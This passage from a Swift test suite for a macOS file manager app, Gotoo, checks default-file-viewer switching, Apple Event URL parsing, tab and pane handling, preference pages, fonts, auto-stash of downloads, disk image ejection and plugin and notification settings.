        backend.globalFileViewer = "app.cosmil.explorer"
        let thirdPartyStatus = service.currentStatus()
        #expect(thirdPartyStatus.isFinderDefault == false)
        #expect(thirdPartyStatus.isGotooDefault == false)
        #expect(thirdPartyStatus.summaryText.contains("Cosmil"))
        #expect(thirdPartyStatus.summaryText.contains("访达"))

        // 3. Set Gotoo as default -> succeeds
        let setResult = await service.setGotooAsDefault()
        #expect(setResult.succeeded == true)
        #expect(setResult.warningMessage == nil)
        #expect(setResult.errorMessage == nil)
        #expect(setResult.status.isGotooDefault == true)
        #expect(setResult.status.badgeText == "已生效")
        #expect(backend.globalFileViewer == DefaultFileManagerService.gotooBundleID)
        #expect(backend.folderHandlerURL?.path == "/Applications/Gotoo.app")

        // 4. Restore Finder as default -> succeeds
        let restoreResult = await service.restoreFinderAsDefault()
        #expect(restoreResult.succeeded == true)
        #expect(restoreResult.status.isFinderDefault == true)
        #expect(restoreResult.status.badgeText == "未接管")
        #expect(backend.globalFileViewer == nil)
        #expect(backend.folderHandlerURL?.path == DefaultFileManagerService.finderAppURL.path)

        // 5. Partial failure when folder handler update fails
        backend.setFolderError = "Permission denied"
        let partialResult = await service.setGotooAsDefault()
        #expect(partialResult.succeeded == false)
        #expect(partialResult.warningMessage != nil)
        #expect(partialResult.status.isPartiallyGotoo == true)
        #expect(partialResult.status.badgeText == "部分生效")
        backend.setFolderError = nil

        // 6. Missing Gotoo.app -> fails without modifying backend
        let missingBackend = MockDefaultFileManagerBackend(gotooAppURL: nil)
        let missingService = DefaultFileManagerService(backend: missingBackend)
        let missingResult = await missingService.setGotooAsDefault()
        #expect(missingResult.succeeded == false)
        #expect(missingResult.errorMessage != nil)
        #expect(missingBackend.globalFileViewer == nil)
        #expect(missingBackend.folderHandlerURL?.path == DefaultFileManagerService.finderAppURL.path)
    }

    @MainActor
    @Test("AppDelegate.extractFileURLs parses single descriptor, AEList, and deduplicates paths")
    func appDelegateExtractsAppleEventFileURLs() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }
        let fileA = dir.appendingPathComponent("alpha.txt")
        let fileB = dir.appendingPathComponent("beta.txt")
        FileManager.default.createFile(atPath: fileA.path, contents: Data())
        FileManager.default.createFile(atPath: fileB.path, contents: Data())

        let singleDesc = NSAppleEventDescriptor(fileURL: fileA)
        let singleExtracted = AppDelegate.extractFileURLs(from: singleDesc)
        #expect(singleExtracted == [fileA.standardizedFileURL])

        let listDesc = NSAppleEventDescriptor.list()
        listDesc.insert(NSAppleEventDescriptor(fileURL: fileA), at: 1)
        listDesc.insert(NSAppleEventDescriptor(fileURL: fileB), at: 2)
        listDesc.insert(NSAppleEventDescriptor(fileURL: fileA), at: 3)

        let listExtracted = AppDelegate.extractFileURLs(from: listDesc)
        #expect(listExtracted == [fileA.standardizedFileURL, fileB.standardizedFileURL])

        let posixDesc = NSAppleEventDescriptor(string: fileA.path)
        #expect(AppDelegate.extractFileURLs(from: posixDesc) == [fileA.standardizedFileURL])

        let fileURLStringDesc = NSAppleEventDescriptor(string: fileB.absoluteString)
        #expect(AppDelegate.extractFileURLs(from: fileURLStringDesc) == [fileB.standardizedFileURL])

        let bookmarkData = try fileA.bookmarkData()
        let bookmarkDesc = try #require(
            NSAppleEventDescriptor(descriptorType: DescType(typeBookmarkData), data: bookmarkData)
        )
        #expect(
            AppDelegate.extractFileURLs(from: bookmarkDesc).map { $0.resolvingSymlinksInPath().path }
                == [fileA.resolvingSymlinksInPath().path]
        )

        let mixedList = NSAppleEventDescriptor.list()
        mixedList.insert(NSAppleEventDescriptor(fileURL: fileA), at: 1)
        mixedList.insert(posixDesc, at: 2)
        mixedList.insert(fileURLStringDesc, at: 3)
        mixedList.insert(NSAppleEventDescriptor(string: fileA.absoluteString), at: 4)
        #expect(AppDelegate.extractFileURLs(from: mixedList) == [fileA.standardizedFileURL, fileB.standardizedFileURL])
    }

    @MainActor
    @Test("MainWindowController handles external folder open and file reveal requests")
    func mainWindowControllerHandlesExternalOpenAndReveal() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }
        let folderA = dir.appendingPathComponent("FolderA", isDirectory: true)
        let folderB = dir.appendingPathComponent("FolderB", isDirectory: true)
        try FileManager.default.createDirectory(at: folderA, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: folderB, withIntermediateDirectories: true)
        let targetFile = folderB.appendingPathComponent("notes.md")
        FileManager.default.createFile(atPath: targetFile.path, contents: Data("hello".utf8))

        let state = AppState.shared
        let origSettings = state.settings
        let origTabs = state.currentWorkspaceTabsSnapshot()
        let origActiveIdx = state.activeTabIndex ?? 0
        state.updateSettings {
            $0.activeWorkspaceID = nil
            $0.showSidebar = true
            $0.showPreview = false
        }

        let controller = MainWindowController()
        controller.previewPanel.disableLiveQuickLookView = true
        defer {
            controller.terminalPanel.terminateSession()
            controller.window?.orderOut(nil)
            state.updateSettings { $0 = origSettings }
            if !origTabs.isEmpty {
                state.revertToWorkspaceSnapshot(tabs: origTabs, activeTabIndex: origActiveIdx)
            }
        }
        controller.bootstrap()

        let initialCount = state.tabs.count
        controller.openExternalURLs([folderA])
        #expect(state.activePane?.currentURL.standardizedFileURL.path == folderA.standardizedFileURL.path)
        let afterFirstOpenCount = state.tabs.count

        // Re-opening same folder reuses the existing tab instead of opening duplicates
        controller.openExternalURLs([folderA])
        #expect(state.tabs.count == afterFirstOpenCount)
        #expect(state.activePane?.currentURL.standardizedFileURL.path == folderA.standardizedFileURL.path)

        // Revealing a file opens its parent folder and selects the file
        controller.revealExternalURLs([targetFile])
        #expect(state.tabs.count >= initialCount)
        #expect(state.activePane?.currentURL.standardizedFileURL.path == folderB.standardizedFileURL.path)
        let selectedPaths = Set(state.activePane?.selection.map { $0.standardizedFileURL.path } ?? [])
        #expect(selectedPaths.contains(targetFile.standardizedFileURL.path))
    }

    @MainActor
    @Test("MainWindowController.revealExternalURLs syncs tabBarView, skips search/archive panes, and reuses dual-pane visible match")
    func mainWindowRevealExternalURLsTabSyncAndPaneMatching() async throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }
        let folderA = dir.appendingPathComponent("FolderA", isDirectory: true)
        let folderB = dir.appendingPathComponent("FolderB", isDirectory: true)
        let folderC = dir.appendingPathComponent("FolderC", isDirectory: true)
        try FileManager.default.createDirectory(at: folderA, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: folderB, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: folderC, withIntermediateDirectories: true)
        let fileB = folderB.appendingPathComponent("airdrop_photo.png")
        let fileC = folderC.appendingPathComponent("airdrop_doc.pdf")
        FileManager.default.createFile(atPath: fileB.path, contents: Data("png".utf8))
        FileManager.default.createFile(atPath: fileC.path, contents: Data("pdf".utf8))

        let state = AppState.shared
        let origSettings = state.settings
        let origTabs = state.currentWorkspaceTabsSnapshot()
        let origActiveIdx = state.activeTabIndex ?? 0
        state.updateSettings {
            $0.activeWorkspaceID = nil
            $0.showSidebar = true
            $0.showPreview = false
        }

        let controller = MainWindowController()
        controller.previewPanel.disableLiveQuickLookView = true
        defer {
            controller.terminalPanel.terminateSession()
            controller.window?.orderOut(nil)
            state.updateSettings { $0 = origSettings }
            if !origTabs.isEmpty {
                state.revertToWorkspaceSnapshot(tabs: origTabs, activeTabIndex: origActiveIdx)
            }
        }
        controller.bootstrap()

        var searchPane = PaneState(currentURL: folderB)
        searchPane.isSearching = true
        searchPane.searchQuery = "old query"
        let searchTab = WindowTab(layout: .single, panes: [searchPane], activePaneID: searchPane.id)

        let archivePane = PaneState(currentURL: folderB, activeArchiveURL: folderB.appendingPathComponent("bundle.zip"))
        let archiveTab = WindowTab(layout: .single, panes: [archivePane], activePaneID: archivePane.id)

        let dualLeftPane = PaneState(currentURL: folderC)
        let dualRightPane = PaneState(currentURL: folderA)
        let dualTab = WindowTab(
            layout: .vertical,
            panes: [dualLeftPane, dualRightPane],
            activePaneID: dualRightPane.id
        )

        state.setTabsForTesting([searchTab, archiveTab, dualTab], activeID: searchTab.id)
        controller.reloadAllVisiblePanes()
        await controller.waitForPendingDirectoryLoads()

        controller.revealExternalURLs([fileB])
        #expect(state.tabs.count == 4)
        #expect(controller.tabBarView.renderedTabIDsForTesting == state.tabs.map(\.id))
        #expect(controller.tabBarView.renderedActiveTabIDForTesting == state.activeTabID)
        #expect(state.activeTabID != searchTab.id)
        #expect(state.activeTabID != archiveTab.id)

        await controller.waitForPendingDirectoryLoads()
        #expect(state.activePane?.currentURL.standardizedFileURL.path == folderB.standardizedFileURL.path)
        let selectedPathsB = Set(state.activePane?.selection.map { $0.standardizedFileURL.path } ?? [])
        #expect(selectedPathsB.contains(fileB.standardizedFileURL.path))

        controller.revealExternalURLs([fileC])
        #expect(state.tabs.count == 4)
        #expect(state.activeTabID == dualTab.id)
        #expect(state.activeTab?.activePaneID == dualLeftPane.id)
        #expect(controller.tabBarView.renderedTabIDsForTesting == state.tabs.map(\.id))
        #expect(controller.tabBarView.renderedActiveTabIDForTesting == dualTab.id)

        await controller.waitForPendingDirectoryLoads()
        #expect(state.activePane?.id == dualLeftPane.id)
        #expect(state.activePane?.currentURL.standardizedFileURL.path == folderC.standardizedFileURL.path)
        let selectedPathsC = Set(state.activePane?.selection.map { $0.standardizedFileURL.path } ?? [])
        #expect(selectedPathsC.contains(fileC.standardizedFileURL.path))
    }

    @MainActor
    @Test("PreferencesWindowController general page reflects DefaultFileManagerService status")
    func preferencesBehaviorTabShowsDefaultFileManagerStatus() {
        let backend = MockDefaultFileManagerBackend()
        let service = DefaultFileManagerService(backend: backend)
        let prefs = PreferencesWindowController(restoreLastCategory: false)
        prefs.defaultFileManagerService = service

        prefs.showPage(.general)
        #expect(prefs.currentDefaultFileManagerSummaryText?.contains("访达") == true)

        backend.globalFileViewer = DefaultFileManagerService.gotooBundleID
        backend.folderHandlerURL = URL(fileURLWithPath: "/Applications/Gotoo.app")
        prefs.showPage(.general)
        #expect(prefs.currentDefaultFileManagerSummaryText?.contains("Gotoo") == true)
    }

    @MainActor
    @Test("PreferencesWindowController preserves scroll position on general page rebuilds and windowDidBecomeKey")
    func preferencesBehaviorTabPreservesScrollPosition() {
        let backend = MockDefaultFileManagerBackend()
        let service = DefaultFileManagerService(backend: backend)
        let prefs = PreferencesWindowController(restoreLastCategory: false)
        prefs.defaultFileManagerService = service

        prefs.showPage(.general)
        prefs.window?.layoutIfNeeded()
        prefs.scrollBodyToForTesting(y: 180)
        let scrolledY = prefs.currentBodyScrollY
        #expect(scrolledY > 100)

        // Same-page rebuild preserves scroll
        prefs.showPage(.general)
        #expect(abs(prefs.currentBodyScrollY - scrolledY) < 1.0)

        // Becoming key with unchanged status does not jump to top
        prefs.windowDidBecomeKey(Notification(name: NSWindow.didBecomeKeyNotification))
        #expect(abs(prefs.currentBodyScrollY - scrolledY) < 1.0)

        // Becoming key with externally changed status refreshes summary while preserving scroll
        backend.globalFileViewer = DefaultFileManagerService.gotooBundleID
        backend.folderHandlerURL = URL(fileURLWithPath: "/Applications/Gotoo.app")
        prefs.windowDidBecomeKey(Notification(name: NSWindow.didBecomeKeyNotification))
        #expect(prefs.currentDefaultFileManagerSummaryText?.contains("Gotoo") == true)
        #expect(abs(prefs.currentBodyScrollY - scrolledY) < 1.0)

        // Switching to a different page resets scroll to top
        prefs.showPage(.themes)
        #expect(prefs.currentBodyScrollY == 0)
    }

    @MainActor
    @Test("QuickLaunchService and Preferences support custom editor .app bundles without duplicating built-in editors")
    func customEditorSelectionIntegration() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let customApp = dir.appendingPathComponent("MyCustomNote.app", isDirectory: true)
        try FileManager.default.createDirectory(at: customApp, withIntermediateDirectories: true)

        let choicesWithCustom = QuickLaunchService.detectInstalledEditors(including: customApp.path)
        #expect(choicesWithCustom.contains(where: { $0.path == customApp.path && $0.name.contains("(自定义)") }))

        // Built-in TextEdit should not be duplicated when passed as customPath
        let textEditPath = "/System/Applications/TextEdit.app"
        let choicesWithTextEdit = QuickLaunchService.detectInstalledEditors(including: textEditPath)
        let textEditMatches = choicesWithTextEdit.filter {
            URL(fileURLWithPath: $0.path).standardizedFileURL.path == textEditPath
        }
        #expect(textEditMatches.count <= 1)

        let state = AppState.shared
        let origEditor = state.settings.customEditorApp
        defer {
            state.updateSettings { $0.customEditorApp = origEditor }
        }
        state.updateSettings { $0.customEditorApp = customApp.path }

        let prefs = PreferencesWindowController(restoreLastCategory: false)
        prefs.defaultFileManagerService = DefaultFileManagerService(backend: MockDefaultFileManagerBackend())
        prefs.showPage(.general)
        #expect(prefs.currentEditorChoiceNamesForTesting.contains(where: { $0.contains("MyCustomNote") && $0.contains("(自定义)") }))
    }

    // MARK: - Automation Features Integration (AppInstaller / AutoStash / DiskImageEject)

    @Test("UserSettings Codable round-trip and backwards-compatible defaults for automation settings")
    func userSettingsAutomationCodableRoundTrip() throws {
        // Legacy JSON missing all 4 new keys decodes to safe defaults
        let legacyJSON = Data("{}".utf8)
        let decodedLegacy = try JSONDecoder().decode(UserSettings.self, from: legacyJSON)
        #expect(decodedLegacy.autoInstallAppPackages == false)
        #expect(decodedLegacy.autoEjectAfterAppInstall == true)
        #expect(decodedLegacy.autoStashNewItems == true)
        #expect(decodedLegacy.autoStashDirectories.isEmpty)

        // Full round-trip with customized values
        var custom = UserSettings()
        custom.autoInstallAppPackages = true
        custom.autoEjectAfterAppInstall = false
        custom.autoStashNewItems = false
        custom.autoStashDirectories = ["/tmp/watch-a", "/tmp/watch-b"]
        let encoded = try JSONEncoder().encode(custom)
        let decoded = try JSONDecoder().decode(UserSettings.self, from: encoded)
        #expect(decoded.autoInstallAppPackages == true)
        #expect(decoded.autoEjectAfterAppInstall == false)
        #expect(decoded.autoStashNewItems == false)
        #expect(decoded.autoStashDirectories == ["/tmp/watch-a", "/tmp/watch-b"])

        // Additive directory helpers preserve default Downloads and normalize back to []
        var dirSettings = UserSettings()
        let fakeDownloads = "/tmp/fake-downloads"
        dirSettings.addAutoStashDirectories(["/tmp/extra-one"], defaultDownloadsPath: fakeDownloads)
        #expect(dirSettings.autoStashDirectories == [fakeDownloads, "/tmp/extra-one"])
        dirSettings.addAutoStashDirectories(["/tmp/extra-one", "/tmp/extra-two"], defaultDownloadsPath: fakeDownloads)
        #expect(dirSettings.autoStashDirectories == [fakeDownloads, "/tmp/extra-one", "/tmp/extra-two"])
        dirSettings.removeAutoStashDirectory("/tmp/extra-one", defaultDownloadsPath: fakeDownloads)
        #expect(dirSettings.autoStashDirectories == [fakeDownloads, "/tmp/extra-two"])
        dirSettings.removeAutoStashDirectory("/tmp/extra-two", defaultDownloadsPath: fakeDownloads)
        #expect(dirSettings.autoStashDirectories.isEmpty)
    }

    @MainActor
    @Test("PreferencesWindowController behavior tab renders installer and auto-stash controls")
    func preferencesBehaviorTabShowsAutomationControls() {
        let state = AppState.shared
        let orig = state.settings
        defer { state.updateSettings { $0 = orig } }

        state.updateSettings {
            $0.autoInstallAppPackages = false
            $0.autoEjectAfterAppInstall = true
            $0.autoStashNewItems = false
            $0.autoStashDirectories = []
        }

        let prefs = PreferencesWindowController(restoreLastCategory: false)
        prefs.defaultFileManagerService = DefaultFileManagerService(backend: MockDefaultFileManagerBackend())
        prefs.showPage(.general)

        let texts = prefs.renderedTextsInBodyForTesting
        #expect(texts.contains(GotooL10n.text("prefs.section.general.installer", defaultValue: "Auto-Install Packages (DMG / ZIP / App)")))
        #expect(texts.contains(GotooL10n.text("prefs.general.installer.autoInstallTitle", defaultValue: "Auto-Open Packages & Copy to Applications")))
        #expect(texts.contains(GotooL10n.text("prefs.general.installer.autoEjectTitle", defaultValue: "Auto-Eject Mounted Disk Image After Install")))
        #expect(texts.contains(GotooL10n.text("prefs.section.general.stash", defaultValue: "Stash Shelf Automation")))
        #expect(texts.contains(GotooL10n.text("prefs.general.stash.autoIngestTitle", defaultValue: "Auto-Add New Downloads to Stash Shelf")))
        #expect(texts.contains(GotooL10n.text("prefs.general.stash.defaultDownloads", defaultValue: "~/Downloads (Default)")))
    }

    @MainActor
    @Test("StashShelfView auto-stash toggle button updates state and invokes callback")
    func stashShelfAutoStashToggleCallback() {
        let shelf = StashShelfView(frame: NSRect(x: 0, y: 0, width: 760, height: 48))
        shelf.layoutSubtreeIfNeeded()

        var received: [Bool] = []
        shelf.onToggleAutoStash = { enabled in
            received.append(enabled)
        }

        shelf.setAutoStashEnabled(false)
        #expect(shelf.isAutoStashEnabled == false)

        shelf.triggerAutoStashToggleForTesting()
        #expect(shelf.isAutoStashEnabled == true)
        #expect(received == [true])

        shelf.triggerAutoStashToggleForTesting()
        #expect(shelf.isAutoStashEnabled == false)
        #expect(received == [true, false])
    }

    @MainActor
    @Test("FileContextMenu offers install-to-Applications for DMG/ZIP/external App only")
    func fileContextMenuInstallToApplicationsVisibility() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let dmgURL = dir.appendingPathComponent("Sample.dmg")
        let txtURL = dir.appendingPathComponent("Readme.txt")
        let externalAppURL = dir.appendingPathComponent("Demo.app", isDirectory: true)
        FileManager.default.createFile(atPath: dmgURL.path, contents: Data())
        FileManager.default.createFile(atPath: txtURL.path, contents: Data())
        try FileManager.default.createDirectory(at: externalAppURL, withIntermediateDirectories: true)

        let installTitle = GotooL10n.text("contextMenu.installToApplications", defaultValue: "Auto-Install to Applications")
        let menuBuilder = FileContextMenu()
        let dmgMenu = menuBuilder.buildMenu(for: [FileService.makeEntry(for: dmgURL)], directory: dir, hasClipboard: false, hasOtherPane: false)
        #expect(dmgMenu.items.contains(where: { $0.title == installTitle }))

        let appMenu = menuBuilder.buildMenu(for: [FileService.makeEntry(for: externalAppURL)], directory: dir, hasClipboard: false, hasOtherPane: false)
        #expect(appMenu.items.contains(where: { $0.title == installTitle }))

        let txtMenu = menuBuilder.buildMenu(for: [FileService.makeEntry(for: txtURL)], directory: dir, hasClipboard: false, hasOtherPane: false)
        #expect(!txtMenu.items.contains(where: { $0.title == installTitle }))
    }

    @MainActor
    @Test("MainWindowController ejectAllAppDiskImages uses injected service and reports status")
    func mainWindowControllerEjectAllAppDiskImagesWithMockService() async {
        struct MockEjectBackend: DiskImageEjectBackend {
            let plistData: Data
            func fetchHdiutilInfoPlist() async throws -> Data { plistData }
            func mountPointContainsAppOrInstaller(at mountPoint: URL) -> Bool { true }
            func eject(image: MountedDiskImage) async -> String? { nil }
        }

        let samplePlist = """
            <?xml version="1.0" encoding="UTF-8"?>
            <!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
            <plist version="1.0">
            <dict>
                <key>images</key>
                <array>
                    <dict>
                        <key>image-path</key>
                        <string>/Users/tester/Downloads/Cursor.dmg</string>
                        <key>system-entities</key>
                        <array>
                            <dict>
                                <key>dev-entry</key>
                                <string>/dev/disk9s1</string>
                                <key>mount-point</key>
                                <string>/Volumes/Cursor</string>
                            </dict>
                        </array>
                    </dict>
                </array>
            </dict>
            </plist>
            """

        let state = AppState.shared
        let origSettings = state.settings
        let origTabs = state.currentWorkspaceTabsSnapshot()
        let origActiveIdx = state.activeTabIndex ?? 0
        state.updateSettings {
            $0.activeWorkspaceID = nil
            $0.showPreview = false
        }

        let controller = MainWindowController()
        controller.previewPanel.disableLiveQuickLookView = true
        controller.diskImageEjectService = DiskImageEjectService(
            backend: MockEjectBackend(plistData: Data(samplePlist.utf8))
        )
        defer {
            controller.terminalPanel.terminateSession()
            controller.window?.orderOut(nil)
            state.updateSettings { $0 = origSettings }
            if !origTabs.isEmpty {
                state.revertToWorkspaceSnapshot(tabs: origTabs, activeTabIndex: origActiveIdx)
            }
        }
        controller.bootstrap()

        let report = await controller.ejectAllAppDiskImagesAsync()
        #expect(report.attemptedCount == 1)
        #expect(report.ejectedCount == 1)
        #expect(report.succeeded == true)
        #expect(state.statusMessage == report.summaryMessage)
        #expect(state.statusSeverity == .success)

        // Verify StashShelfView live toggle syncs AppState.settings.autoStashNewItems
        controller.stashShelf.setAutoStashEnabled(false)
        controller.stashShelf.triggerAutoStashToggleForTesting()
        #expect(state.settings.autoStashNewItems == true)
        controller.stashShelf.triggerAutoStashToggleForTesting()
        #expect(state.settings.autoStashNewItems == false)

        // Verify ejectAllAppDiskImages shortcut has zero default conflicts
        let ejectBinding = ShortcutRegistry.defaultBinding(for: .ejectAllAppDiskImages)
        #expect(ShortcutRegistry.findConflict(for: ejectBinding, excluding: .ejectAllAppDiskImages, custom: [:]) == nil)
    }

    @MainActor
    @Test("Auto-stash silently pops StashShelf open without overwriting status reminder")
    func autoStashSilentlyPopsStashShelf() async throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let state = AppState.shared
        let origSettings = state.settings
        let origStash = state.stashEntries
        let origTabs = state.currentWorkspaceTabsSnapshot()
        let origActiveIdx = state.activeTabIndex ?? 0

        state.clearStash()
        state.updateSettings {
            $0.activeWorkspaceID = nil
            $0.showPreview = false
            $0.autoStashNewItems = true
            $0.autoInstallAppPackages = false
            $0.autoStashDirectories = [dir.path]
        }

        let controller = MainWindowController()
        controller.previewPanel.disableLiveQuickLookView = true
        controller.autoStashService.stabilityDelay = 0.04
        controller.autoStashService.fallbackPollInterval = nil
        defer {
            controller.autoStashService.stop()
            controller.terminalPanel.terminateSession()
            controller.window?.orderOut(nil)
            state.clearStash()
            if !origStash.isEmpty {
                state.addToStash(origStash, silent: true)
            }
            state.updateSettings { $0 = origSettings }
            if !origTabs.isEmpty {
                state.revertToWorkspaceSnapshot(tabs: origTabs, activeTabIndex: origActiveIdx)
            }
        }
        controller.bootstrap()
        controller.syncAutoStashService(forceStartInTests: true)
        #expect(controller.stashShelf.isHidden == true)

        state.setStatus("原始状态消息", severity: .info)
        let downloaded = dir.appendingPathComponent("Archive.zip")
        try Data("zipdata".utf8).write(to: downloaded)
        controller.autoStashService.scanNowForTesting()

        let deadline = Date().addingTimeInterval(2.0)
        while state.stashEntries.isEmpty && Date() < deadline {
            try await Task.sleep(for: .milliseconds(20))
        }

        #expect(state.stashEntries.contains(where: { $0.url.standardizedFileURL.path == downloaded.standardizedFileURL.path }))
        #expect(controller.stashShelf.isHidden == false)
        #expect(state.statusMessage == "原始状态消息")
    }

    @Test("UserSettings decodes, trims, and migrates custom UI and terminal font families")
    func userSettingsFontFamilyCodableRoundTrip() throws {
        let legacyJSON = #"{}"#
        let legacy = try JSONDecoder().decode(UserSettings.self, from: Data(legacyJSON.utf8))
        #expect(legacy.uiFontFamily == "")
        #expect(legacy.terminalFontFamily == "")

        var custom = UserSettings()
        custom.uiFontFamily = "PingFang SC"
        custom.terminalFontFamily = "Menlo"
        let encoded = try JSONEncoder().encode(custom)
        let decoded = try JSONDecoder().decode(UserSettings.self, from: encoded)
        #expect(decoded.uiFontFamily == "PingFang SC")
        #expect(decoded.terminalFontFamily == "Menlo")

        let spacedJSON = #"{"uiFontFamily":"  Helvetica Neue  ","terminalFontFamily":"  Menlo \n"}"#
        let trimmed = try JSONDecoder().decode(UserSettings.self, from: Data(spacedJSON.utf8))
        #expect(trimmed.uiFontFamily == "Helvetica Neue")
        #expect(trimmed.terminalFontFamily == "Menlo")
    }

    @MainActor
    @Test("SystemFontCatalog enumerates, filters, and resolves installed macOS fonts with fallback")
    func systemFontCatalogEnumerationFilteringAndResolution() {
        let allInstalled = SystemFontCatalog.installedFontOptions(forceRefresh: true)
        #expect(!allInstalled.isEmpty)
        #expect(allInstalled.allSatisfy { !$0.familyName.isEmpty && !$0.familyName.hasPrefix(".") })

        let uiOptions = SystemFontCatalog.uiFontOptions()
        #expect(uiOptions.first?.isSystemDefault == true)
        #expect(uiOptions.first?.displayName == "跟随系统（默认）")

        let monoOptions = SystemFontCatalog.terminalFontOptions(monospaceOnly: true)
        #expect(monoOptions.first?.isSystemDefault == true)
        #expect(monoOptions.dropFirst().allSatisfy { $0.isMonospace })
        #expect(monoOptions.contains { $0.familyName == "Menlo" })

        let allTermOptions = SystemFontCatalog.terminalFontOptions(monospaceOnly: false)
        #expect(allTermOptions.count >= monoOptions.count)

        let menloHits = SystemFontCatalog.filter(monoOptions, query: "menlo")
        #expect(menloHits.contains { $0.familyName == "Menlo" })

        if SystemFontCatalog.isFamilyInstalled("PingFang SC") {
            let pfHits = SystemFontCatalog.filter(uiOptions, query: "pingfang")
            #expect(pfHits.contains { $0.familyName == "PingFang SC" })
            let pfMedium = SystemFontCatalog.resolveFont(familyName: "PingFang SC", size: 13, weight: .medium)
            #expect(pfMedium.familyName == "PingFang SC")
        }

        let menloBold = SystemFontCatalog.resolveFont(
            familyName: "Menlo",
            size: 12,
            weight: .semibold,
            monospacedFallback: true
        )
        #expect(menloBold.familyName == "Menlo")

        let fallbackUI = SystemFontCatalog.resolveFont(
            familyName: "NonExistentGotooFontXYZ",
            size: 13,
            weight: .regular,
            monospacedFallback: false
        )
        #expect(fallbackUI.pointSize == 13)
        #expect(fallbackUI.familyName != "NonExistentGotooFontXYZ")
    }

    @MainActor
    @Test("PreferencesWindowController and FontPickerPopoverController render and filter custom font controls")
    func preferencesWindowFontCustomizationAndPopoverFiltering() {
        let prefs = PreferencesWindowController(restoreLastCategory: false)
        let uiFontTitle = GotooL10n.text("prefs.themes.uiFont.title", defaultValue: "Interface Font")
        let terminalFontTitle = GotooL10n.text("prefs.themes.terminalFont.title", defaultValue: "Terminal Font")
        prefs.showPage(.themes)
        let appearanceTexts = prefs.renderedTextsInBodyForTesting
        #expect(appearanceTexts.contains(GotooL10n.text("prefs.section.themes.fonts", defaultValue: "Custom Fonts")))
        #expect(appearanceTexts.contains(uiFontTitle))
        #expect(!appearanceTexts.contains(terminalFontTitle))

        prefs.showPage(.terminal)
        let behaviorTexts = prefs.renderedTextsInBodyForTesting
        #expect(behaviorTexts.contains(GotooL10n.text("prefs.terminal.fontTitle", defaultValue: "Built-in Terminal Font")))

        let popover = FontPickerPopoverController(mode: .terminal, selectedFamily: "")
        popover.setMonospaceOnlyForTesting(true)
        popover.applySearchQueryForTesting("Menlo")
        #expect(popover.filteredOptionsForTesting.contains { $0.familyName == "Menlo" })

        var pickedFamily: String?
        popover.onSelectFont = { picked in
            pickedFamily = picked
        }
        popover.selectOptionForTesting(at: 0)
        #expect(pickedFamily == "Menlo")
    }

    @Test("UserSettings PluginSystemSettings and NotificationSettings Codable round-trip with safe legacy defaults")
    func userSettingsPluginAndNotificationCodableRoundTrip() throws {
        let legacyDecoded = try JSONDecoder().decode(UserSettings.self, from: Data("{}".utf8))
        #expect(legacyDecoded.pluginSystem.enabled == true)
        #expect(legacyDecoded.pluginSystem.allowCommunityPlugins == true)
        #expect(legacyDecoded.pluginSystem.registryURL == PluginSystemSettings.defaultRegistryURL)
        #expect(legacyDecoded.pluginSystem.developerModeEnabled == false)
        #expect(legacyDecoded.pluginSystem.localDevPluginPaths.isEmpty)
        #expect(legacyDecoded.notifications.notifyOnTaskCompletion == true)
        #expect(legacyDecoded.notifications.notifyOnAutoInstall == true)
        #expect(legacyDecoded.notifications.allowPluginReminders == true)
        #expect(legacyDecoded.notifications.reminderDeliveryStyle == .bubbleAndSystem)
        #expect(legacyDecoded.notifications.quietHoursEnabled == false)
        #expect(legacyDecoded.notifications.quietHoursStartHour == 22)
        #expect(legacyDecoded.notifications.quietHoursEndHour == 8)

        var custom = UserSettings()
        custom.pluginSystem.enabled = false
        custom.pluginSystem.allowCommunityPlugins = false
        custom.pluginSystem.registryURL = "https://mirror.example.com/plugins/registry.json"
        custom.pluginSystem.developerModeEnabled = true
        custom.pluginSystem.enableWebViewInspector = true
        custom.pluginSystem.verbosePluginLogging = true
        custom.pluginSystem.addLocalDevPluginPaths(["/tmp/plugin-a", "/tmp/plugin-a/", "/tmp/plugin-b"])
        #expect(custom.pluginSystem.localDevPluginPaths == ["/tmp/plugin-a", "/tmp/plugin-b"])
        custom.pluginSystem.removeLocalDevPluginPath("/tmp/plugin-a")
        #expect(custom.pluginSystem.localDevPluginPaths == ["/tmp/plugin-b"])

        custom.notifications.notifyOnTaskCompletion = false
        custom.notifications.allowPluginReminders = true
        custom.notifications.reminderDeliveryStyle = .bubbleOnly
        custom.notifications.quietHoursEnabled = true
        custom.notifications.quietHoursStartHour = 23
        custom.notifications.quietHoursEndHour = 7

        let encoded = try JSONEncoder().encode(custom)
        let decoded = try JSONDecoder().decode(UserSettings.self, from: encoded)
        #expect(decoded.pluginSystem == custom.pluginSystem)
        #expect(decoded.notifications == custom.notifications)

        // Out-of-bounds quiet hours clamp to 0...23 and blank registryURL falls back to default
        let clampedJSON = Data(
            """
            {
              "pluginSystem": { "registryURL": "   " },
              "notifications": { "quietHoursStartHour": 99, "quietHoursEndHour": -5 }
            }
            """.utf8)
        let clamped = try JSONDecoder().decode(UserSettings.self, from: clampedJSON)
        #expect(clamped.pluginSystem.registryURL == PluginSystemSettings.defaultRegistryURL)
        #expect(clamped.notifications.quietHoursStartHour == 23)
        #expect(clamped.notifications.quietHoursEndHour == 0)
    }

    @MainActor
    @Test("PreferencesWindowController 12-page catalog, cross-page search, live Plugins/Developer/Notifications wiring, and single-page sidebar toggles")
    func preferencesRexSearchAndNewPages() {
        let state = AppState.shared
        let origPluginSettings = state.settings.pluginSystem
        defer {
            state.updateSettings { $0.pluginSystem = origPluginSettings }
            PluginManager.shared.reloadAll()
        }
        state.updateSettings {
            $0.pluginSystem.enabled = true
            $0.pluginSystem.disabledPluginIDs = []
        }
        PluginManager.shared.reloadAll()

        #expect(PreferencesPageID.allCases.count == 13)
        #expect(PreferencesPageID.sidebarGroups.count == 4)
        #expect(PreferencesPageID(rawValue: "plugins") == .plugins)
